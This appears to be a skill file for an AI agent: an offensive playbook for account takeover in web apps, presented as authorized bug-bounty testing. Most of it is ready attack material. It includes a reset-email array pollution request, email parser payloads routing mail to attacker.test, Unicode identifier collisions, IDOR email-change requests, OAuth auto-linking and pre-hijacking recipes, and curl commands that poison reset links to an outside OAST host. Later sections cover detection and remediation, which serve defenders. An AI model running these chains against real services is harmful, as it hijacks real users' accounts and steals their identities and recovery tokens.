---
name: godmode-account-takeover
description: "Chain-first account takeover (ATO) for authorized web and bug bounty testing: reset token flaws (weak PRNG, unbound, reusable, leaked), reset email parameter pollution (CVE-2023-7028), Host header reset poisoning, email parser differentials (RFC 2047 encoded-word, Unicode overflow, malformed Punycode), Unicode normalization and case-mapping collisions of identifiers, pre-account takeover (classic-federated merge, unexpired email change, non-verifying IdP), OAuth/SSO auto-linking by unverified email (nOAuth), cookie tossing into linking, IDOR on email or phone change, and sessions that survive reset. Load when the goal is taking over another user's account or proving that impact from a lower bug. Do not use for credential brute force or 2FA-only bypass (use godmode-auth-bypass, godmode-mfa-bypass) or general OAuth protocol testing (use godmode-oauth)."
version: "1.0.0"
last_verified: "2026-12-31"
category: auth
surface: "Web application / identity, recovery and account-linking flows"
severity: critical
difficulty: intermediate
triggers:
  - "account takeover"
  - "ato"
  - "password reset token"
  - "reset email parameter pollution"
  - "pre-account takeover"
  - "email change idor"
  - "unicode normalization username"
  - "email parser differential"
  - "oauth account linking takeover"
  - "chain to account takeover"
tags:
  - ato
  - authentication
  - password-reset
  - account-linking
  - bug-bounty
mitre:
  - T1190
  - T1078
cwe:
  - CWE-640
  - CWE-287
  - CWE-338
  - CWE-1289
  - CWE-613
owasp:
  - "A07:2021"
  - "A07:2025"
  - "WSTG-ATHN-09"
  - "WSTG-IDNT-04"
capec:
  - CAPEC-50
tools:
  - burp-suite
  - hackvertor
  - turbo-intruder
  - autorize
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
  - godmode-auth-bypass
related:
  - godmode-oauth
  - godmode-idor
  - godmode-host-header
  - godmode-mfa-bypass
  - godmode-session-attacks
  - godmode-saml
  - godmode-parameter-pollution
  - godmode-web-cache-poisoning
  - godmode-xss
  - godmode-cspt
authorization: required
sources:
  - title: "PortSwigger Research — Splitting the email atom: exploiting parsers to bypass access controls (Gareth Heyes)"
    url: "https://portswigger.net/research/splitting-the-email-atom"
    date: "2024-08-07"
    kind: research
  - title: "Black Hat USA 2025 — Lost in Translation: Exploiting Unicode Normalization (Ryan and Isabella Barnett), slides"
    url: "https://i.blackhat.com/BH-USA-25/Presentations/USA-25-Barnett-Lost-In-Translation-Exploiting-Unicode-compressed.pdf"
    date: "2025-08"
    kind: talk
  - title: "Voorivex — OAuth Non-Happy Path to ATO (Omid Rezaei)"
    url: "https://blog.voorivex.team/oauth-non-happy-path-to-ato"
    date: "2024-11-22"
    kind: writeup
  - title: "Sudhodanan and Paverd — Pre-hijacked accounts: An Empirical Study of Security Failures in User Account Creation on the Web (USENIX Security 2022)"
    url: "https://www.usenix.org/conference/usenixsecurity22/presentation/sudhodanan"
    date: "2022-08"
    kind: research
  - title: "MSRC — Pre-hijacking attacks on web user accounts"
    url: "https://msrc.microsoft.com/blog/2022/05/pre-hijacking-attacks"
    date: "2022-05"
    kind: blog
  - title: "Semperis — nOAuth abuse alert: full account takeover of Entra ID SaaS apps"
    url: "https://www.semperis.com/blog/noauth-abuse-alert-full-account-takeover/"
    date: "2025-06-26"
    kind: research
  - title: "Snyk Labs — Hijacking OAuth flows via cookie tossing (Elliot Ward, CVE-2024-21583)"
    url: "https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/"
    date: "2024-11-26"
    kind: research
  - title: "CVE-2025-1796 — langgenius/dify password reset codes from random.randint (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-1796"
    date: "2025-03-20"
    kind: cve
  - title: "CVE-2023-7028 — GitLab password reset email delivered to unverified address (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2023-7028"
    date: "2024-01-12"
    kind: cve
  - title: "SonicWall Capture Labs — GitLab account takeover (CVE-2023-7028) analysis"
    url: "https://www.sonicwall.com/blog/gitlab-account-takeover"
    date: "2024-01"
    kind: blog
  - title: "CVE-2024-21725 — Joomla mail address escaping XSS (email atom chain) (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2024-21725"
    date: "2024-02-20"
    kind: cve
  - title: "CVE-2025-61132 — braindump Host header password reset poisoning (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-61132"
    date: "2025-10-23"
    kind: cve
  - title: "PortSwigger Web Security Academy — Password reset poisoning"
    url: "https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning"
    kind: docs
  - title: "OWASP WSTG v4.2 — Testing for Weak Password Change or Reset Functionalities"
    url: "https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/"
    kind: standard
---

# Account Takeover — Chaining Recovery, Identity and Linking Flaws

Account takeover is rarely one bug. It is the point where a reset flow, an identifier parser, an account-linking rule or a session store trusts something the attacker controls. This skill is a router and a chain builder: map every way an account's identity can be asserted or changed, find the step that trusts an unverified value, and prove the takeover against a second account you own. Single-surface depth lives in the linked skills (`godmode-auth-bypass`, `godmode-oauth`, `godmode-mfa-bypass`, `godmode-host-header`, `godmode-idor`).

> **Authorization:** Only run these techniques against systems within a written, authorized scope (signed engagement, bug-bounty program policy, your own lab, or a CTF). Confirm scope and rules of engagement before acting. See `godmode-rules-of-engagement`. Every takeover is proven attacker-account against victim-account where you own both. Never trigger resets, linking or email changes on real users.

## Quick Workflow

1. **Create two accounts** (attacker A, victim V) on mailboxes and domains you control, plus one federated login per IdP the app offers.
2. **Map the identity graph:** signup, login, password reset, email change, phone change, username change, OAuth/SSO link and unlink, invite acceptance, MFA enrolment and recovery, session list and logout.
3. **For each edge, ask:** what identifier is trusted, is it verified, who can change it, and does the server re-check ownership at the final step?
4. **Test the cheap high-yield edges first:** reset parameter pollution, Host header in reset, token reuse and binding, email change without verification or re-auth, auto-linking by email.
5. **Test identifier canonicalization:** encoded-word and Unicode-overflow emails, NFKC/case collisions, Punycode.
6. **Test persistence:** do V's other sessions, API tokens and linked identities survive a reset or email change?
7. **Chain** lower bugs (XSS, CSRF, open redirect, CSPT, cache deception, cookie tossing) into one of the edges above.
8. **Prove** with A logging in as V on accounts you own; capture the request sequence for the report.

---

## Reconnaissance & Surface Mapping

```text
/register /signup /login /logout /forgot-password /reset-password /password/reset /users/password
/account/email /settings/email /api/users/{id} /api/me /verify-email /confirm?token= /resend-verification
/oauth/authorize /auth/{provider}/callback /connect/{provider} /link /unlink /sso /saml/acs
/invite/accept /team/join /mfa/setup /mfa/recovery /sessions /api/tokens
```

For each request record: identifier fields (`email`, `username`, `phone`, `user_id`, `sub`), tokens and where they travel (URL, body, cookie, email link), and whether the response or a follow-up email reveals anything. Burp's Logger with a filter on `email|reset|token|link|verify` and Autorize (two sessions) speeds this up.

---

## Detection & Triage

```text
Reset request accepts an array or duplicate email?          -> parameter pollution (Exploitation 1)
Reset link host follows Host / X-Forwarded-Host?             -> poisoning (godmode-host-header)
Reset token short, numeric, time-based or sequential?        -> predict / brute force within rate limit (1)
Token works for a different user id in the confirm step?     -> token not bound (1)
Email change takes effect before the new address is verified? -> pre-ATO / takeover (5, 6)
Email change needs no current password and has no CSRF guard? -> CSRF or XSS to ATO (8)
Signing in with an IdP whose email matches V logs into V?     -> auto-linking (4)
Two spellings of one identifier map to one account?          -> canonicalization (2, 3)
Old sessions alive after reset / email change?               -> persistence finding (7)
```

---

## Exploitation

### 1. Password reset token and request flaws

```http
POST /users/password HTTP/1.1
Content-Type: application/x-www-form-urlencoded

user[email][]=victim@victim-owned.test&user[email][]=attacker@attacker-owned.test
```

GitLab 16.1 to 16.7 (CVE-2023-7028) accepted an array of emails and sent the reset link to every address, verified or not. Try the same shape in every encoding the endpoint accepts: `email=v&email=a`, `email[]=v&email[]=a`, `{"email":["v","a"]}`, `{"email":"v","email":"a"}`, `email=v,a`, `email=v%20a`, `email=v;a`. Full list in [arsenal.md](arsenal.md) §1.

Token weaknesses to test (two accounts, one request each, within rate limits):

- **Predictable:** short numeric codes, timestamps, sequential IDs, or a non-cryptographic PRNG. Dify v0.10.1 (CVE-2025-1796) generated reset codes with Python `random.randint`; an attacker who could observe PRNG output from a workflow tool could predict future codes.
- **Not bound:** request a token for A, submit it with `email=V` or `user_id=V` in the final step.
- **Reusable or long-lived:** use a token twice; use it after 24 hours; use an older token after requesting a newer one.
- **Leaked:** token in the reset API response, in a redirect `Location`, in `Referer` to third-party scripts on the reset page, or in analytics URLs.
- **Code brute force:** 4 to 6 digit codes without per-account lockout. Measure the limit with a few requests, then compute feasibility; do not run a full brute force on production.

### 2. Email address parser differentials (Heyes, 2024-08-07)

When an app authorizes by email domain ("anyone at @corp.example is staff", "SSO for @customer.example"), parsers that disagree on what an address means let an attacker verify an address on a domain they do not own.

```text
# shapes as described in the research; replace attacker.test with your OAST domain
=?x?q?collab=40attacker.test=3e=00?=foo@target-corp.example     encoded-word: = 40 is @, = 3e is >, = 00 null (GitHub case)
=?iso-8859-1?q?collab=40attacker.test=20?=@target-corp.example  valid charset required by some parsers (GitLab web case)
"collab@attacker.test"@target-corp.example                      quoted local-part
(foo)user@(bar)target-corp.example                                comments (RFC 2822); some parsers strip, some keep
collab%attacker.test@target-corp.example                        percent hack (delivered to collab@attacker.test by some MTAs)
```

Probe first: register with an encoded-word that, if decoded, sends to your OAST address. If your collaborator sees an SMTP `RCPT TO` for the decoded address, the stack decodes encoded-words. Hackvertor tags `_encoded_word_encode`, `_unicode_overflow`, `_email_utf7` and the Turbo Intruder script from the research automate the variations. Unicode overflow: some parsers truncate code points modulo 256, so `String.fromCodePoint(0x100 + 0x40)` becomes `@`. Malformed Punycode (`xn--0049`) decoded comma and other characters in vulnerable IDN libraries; the Joomla chain (CVE-2024-21725) turned that into style injection and then RCE via an admin. Full payload set in arsenal §2.

### 3. Unicode normalization and case-mapping collisions

Validate-before-canonicalize (CWE-180, CWE-1289): the uniqueness check runs on one form, storage or login on another. Examples (verified with Python `unicodedata`):

| Input | Code point | After NFKC or case mapping |
|---|---|---|
| `ａdmin` | U+FF41 fullwidth a | NFKC: `admin` |
| `K` (Kelvin sign) | U+212A | lower(): `k` |
| `ſ` (long s) | U+017F | upper(): `S`, NFKC: `s` |
| `ı` (dotless i) | U+0131 | upper(): `I` |
| `ﬀ` | U+FB00 | NFKC: `ff` |
| `＠` | U+FF20 | NFKC: `@` |

Attack pattern: V is `admin@target.test`. Register `ａdmin@target.test` (A owns the mailbox for the raw string at a catch-all, or the app skips verification). If the app NFKC-normalizes at login or at reset lookup but not at the uniqueness check, A's reset or login resolves to V. Also test accent- and case-insensitive database collations, where `admín` and `admin` compare equal. The Barnett talk (Black Hat USA 2025, #4 of PortSwigger's Top 10 of 2025) frames the fix as "normalize before security logic".

### 4. OAuth / SSO account linking

- **Auto-link by email:** sign in with an IdP account whose `email` claim equals V's address. If the app merges into V's existing account without V's consent, that is ATO. Strongest when the IdP does not verify email (non-verifying IdP) or the email claim is mutable: Semperis (2025-06-26) found 9 of 104 tested Entra ID gallery apps vulnerable because they keyed users on the `email` claim; Entra lets a tenant user set `mail` to an unverified domain. The correct key is `iss` + `sub`.
- **Non-happy-path token leak:** Voorivex (2024-11-22) forced the callback into an error branch by switching `response_type` (`id_token`, or `code,id_token` on Google) with `prompt=none`; the error branch redirected to the `Referer`, carrying `code` and `id_token` in the fragment to the attacker page.
- **Cookie tossing into linking:** an attacker who can set cookies from a sibling subdomain pins their own session on the linking endpoint, so V's provider gets linked to A's account (Gitpod CVE-2024-21583, Snyk 2024-11-26). Fixed by `__Host-` cookies.
- `redirect_uri`, `state` and PKCE flaws: see `godmode-oauth`. SAML assertion flaws: see `godmode-saml`.

### 5. Pre-account takeover (Sudhodanan and Paverd, USENIX Security 2022)

A creates the account before V does, then keeps a foothold after V starts using it:

| Variant | Test |
|---|---|
| Classic-federated merge | A registers `v@victim-owned.test` with a password (no verification); V later signs in with an IdP using the same email; the app merges and A's password still works |
| Unexpired session | A registers as V's email, keeps a session open; V recovers the account via reset; A's old session still works |
| Trojan identifier | A registers as V's email and adds A's phone or IdP as a second login method; it survives V's reset |
| Unexpired email change | A registers, starts an email change to A's address, waits; after V claims the account, A completes the change link |
| Non-verifying IdP | A uses an IdP that does not verify email to log in as V's address |

### 6. Email, phone and username change

```http
PUT /api/users/1337/email HTTP/1.1        <- 1337 is V; A's session cookie
Content-Type: application/json

{"email":"attacker@attacker-owned.test"}
```

Test: IDOR on the user id (`godmode-idor`), no current-password requirement, no verification of the new address before it becomes the login identifier, verification link that applies to whichever email is pending at click time, race between two change requests (`godmode-race-condition`), and phone change via SMS code sent to the new number only.

### 7. Persistence after takeover or recovery

After V resets the password or changes email, check that A's old sessions, refresh tokens, API tokens, remembered devices and linked IdPs are revoked (CWE-613). A finding here turns "temporary" ATO into persistent ATO, and also matters defensively: the real user cannot evict the attacker.

### 8. Chains from lower-severity bugs

| Starting bug | Chain to ATO |
|---|---|
| Stored or reflected XSS | read token from `localStorage`, or call email-change API with the victim's session (`godmode-xss`) |
| CSRF on email change | change V's email to A's; then reset (`godmode-csrf`) |
| Open redirect on OAuth `redirect_uri` allow-list | leak `code` or token (`godmode-open-redirect`, `godmode-oauth`) |
| Client-side path traversal | re-target an authenticated fetch to email change (`godmode-cspt`) |
| Web cache deception | cache V's `/api/me` with tokens (`godmode-web-cache-poisoning`) |
| Subdomain takeover | cookie tossing into linking, or OAuth `redirect_uri` on the subdomain (`godmode-subdomain-takeover`) |
| Host header in reset | token to attacker host (`godmode-host-header`) |

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes |
|---|---|---|---|
| 2025-10-23 | CVE-2025-61132 reset poisoning | braindump (Flask) | `url_for(_external=True)` without fixed `SERVER_NAME` built reset links from Host |
| 2025-08 | Unicode normalization (Barnett, BH USA 2025) | identifiers, WAFs, templates | #4 of PortSwigger Top 10 of 2025; normalize before security logic |
| 2025-06-26 | nOAuth still live (Semperis) | Entra ID SaaS apps | 9 of 104 tested apps keyed on mutable `email` claim |
| 2025-03-20 | CVE-2025-1796 weak PRNG reset codes | Dify v0.10.1 | `random.randint` codes predictable from observed output |
| 2024-11-26 | Cookie tossing into OAuth linking | Gitpod CVE-2024-21583 | #10 of Top 10 of 2024 |
| 2024-11-22 | OAuth non-happy path to ATO | Google login integrations | #8 of Top 10 of 2024 |
| 2024-08-07 | Splitting the email atom | GitHub, GitLab, Zendesk, Joomla (CVE-2024-21725) | encoded-word, Unicode overflow, Punycode |
| 2024-01-12 | CVE-2023-7028 reset to unverified email | GitLab 16.1 to 16.7 | array email parameter |

---

## WAF / Filter / Defense Bypass

See [bypasses.md](bypasses.md): email validators that accept encoded-word or quoted forms, rate limits keyed on the exact identifier string (bypass with case, `+tag`, dots, Unicode variants that normalize to the same account), reset throttles keyed on IP only (`X-Forwarded-For` rotation where trusted), and allow-lists that match email domains by suffix.

---

## Proving Impact (Safe PoC)

1. Two accounts you own (A and V). Show V's identifying page before.
2. Run the minimal chain from A's side; capture each request and response.
3. Show A authenticated as V (V's profile page, redacted), then stop: no data export, no settings changes beyond the one under test.
4. Restore V (reset password, revert email) and say so in the report.
5. For "would affect any user" claims, explain the precondition (V must click, V must be logged in, V must not have registered yet) honestly; triage scores by precondition.

---

## Detection / Defender View

- Reset requests with array or duplicate identifier parameters, or with a Host / `X-Forwarded-Host` that is not the canonical domain.
- Multiple reset requests for one account from one client, reset tokens submitted with a different account identifier, and high failure rates on reset code endpoints.
- Email addresses containing `=?`, `?=`, non-ASCII code points that normalize to ASCII, `xn--` labels with unusual decodes, or quotes and comments in the local part.
- Email-change events followed within minutes by a password reset; IdP linking events where the IdP is new for the account; sessions surviving a reset (session store audit).
- Account linking from IdP tenants not associated with the customer.

---

## Remediation

- **Reset tokens:** 128+ bits from a CSPRNG (`secrets.token_urlsafe(32)`), single use, short expiry (15 to 60 minutes), stored hashed, bound to the user id server-side, invalidated on any new request or password change. Accept exactly one scalar identifier; reject arrays.
- **Reset links:** build from a configured canonical origin, never from request headers (Flask `SERVER_NAME`, Django `ALLOWED_HOSTS` plus a fixed base URL).
- **Identifiers:** normalize (NFKC, case-fold) once, before uniqueness checks and before every lookup; store the canonical form; reject or confuse-check mixed-script identifiers. Disable RFC 2047 decoding for address fields; reject `=[?].+[?]=` as a last resort (Heyes).
- **Never authorize by email domain alone**, even from SSO; verify ownership of the domain separately.
- **Linking:** key federated identities on `iss` + `sub`; require the user to be logged in and to confirm before linking; never auto-merge on email.
- **Email change:** require re-authentication and verify the new address before it becomes a login identifier; notify the old address with a revert link.
- **Sessions:** revoke all sessions, refresh tokens and API tokens on password reset and email change; offer a "sign out everywhere".
- Use `__Host-` cookies for session and linking state.

---

## Engagement Cheatsheet

```bash
# 1. reset pollution variants (A and V are your own mailboxes)
for body in 'email=V&email=A' 'email[]=V&email[]=A' 'user[email][]=V&user[email][]=A'; do
  curl -s -X POST https://t/forgot -d "$body" -o /dev/null -w "%{http_code} $body\n"; done
curl -s -X POST https://t/api/forgot -H 'Content-Type: application/json' -d '{"email":["V","A"]}'
# 2. reset poisoning
curl -s -X POST https://t/forgot -H 'Host: <oast>' -d 'email=V'
curl -s -X POST https://t/forgot -H 'X-Forwarded-Host: <oast>' -d 'email=V'
# 3. token binding: token(A) + identifier(V) in the confirm request (Burp Repeater)
# 4. canonicalization: register Hackvertor <@_encoded_word_encode>...<@/_encoded_word_encode> and NFKC variants
# 5. linking: IdP login with V's email on an unverified IdP account you own
# 6. email change IDOR with Autorize; check verification and re-auth
# 7. after V resets: replay A's old session cookie and API token
```

---

## Pitfalls & OPSEC

- A reset email to your own second address is the proof; never point a reset at a real user.
- Many programs rate ATO by user interaction: zero-click (reset pollution, auto-link) scores far higher than one-click (poisoned link the victim must open). State it.
- Pre-ATO findings need the victim to register later; some programs treat them as low severity. Frame the impact (persistent access after the real user signs up).
- Encoded-word and Unicode tests can create unusable accounts; delete them after testing.
- Email providers normalize differently (Gmail ignores dots and `+tags`); do not mistake provider aliasing for an app bug.
- Brute-forcing reset codes on production can lock or alert real users; prove feasibility with arithmetic and a short sample.

---

## Key References

- MITRE ATT&CK: T1190, T1078 · CWE-640, CWE-287, CWE-338, CWE-1289, CWE-613 · OWASP A07:2021, A07:2025, WSTG-ATHN-09, WSTG-IDNT-04 · CAPEC-50
- Heyes, Splitting the email atom (2024-08-07): https://portswigger.net/research/splitting-the-email-atom
- Barnett, Lost in Translation, BH USA 2025: https://i.blackhat.com/BH-USA-25/Presentations/USA-25-Barnett-Lost-In-Translation-Exploiting-Unicode-compressed.pdf
- Voorivex, OAuth Non-Happy Path to ATO (2024-11-22): https://blog.voorivex.team/oauth-non-happy-path-to-ato
- Sudhodanan and Paverd, Pre-hijacked accounts (USENIX Security 2022): https://www.usenix.org/conference/usenixsecurity22/presentation/sudhodanan · MSRC summary: https://msrc.microsoft.com/blog/2022/05/pre-hijacking-attacks
- Semperis, nOAuth (2025-06-26): https://www.semperis.com/blog/noauth-abuse-alert-full-account-takeover/
- Snyk Labs, cookie tossing (2024-11-26): https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/
- CVE-2025-1796: https://www.cve.org/CVERecord?id=CVE-2025-1796 · CVE-2023-7028: https://www.cve.org/CVERecord?id=CVE-2023-7028 and https://www.sonicwall.com/blog/gitlab-account-takeover · CVE-2024-21725: https://www.cve.org/CVERecord?id=CVE-2024-21725 · CVE-2025-61132: https://www.cve.org/CVERecord?id=CVE-2025-61132
- PortSwigger Academy, password reset poisoning: https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning
- OWASP WSTG v4.2: https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/
- Payloads: [arsenal.md](arsenal.md) · bypass ladder: [bypasses.md](bypasses.md)
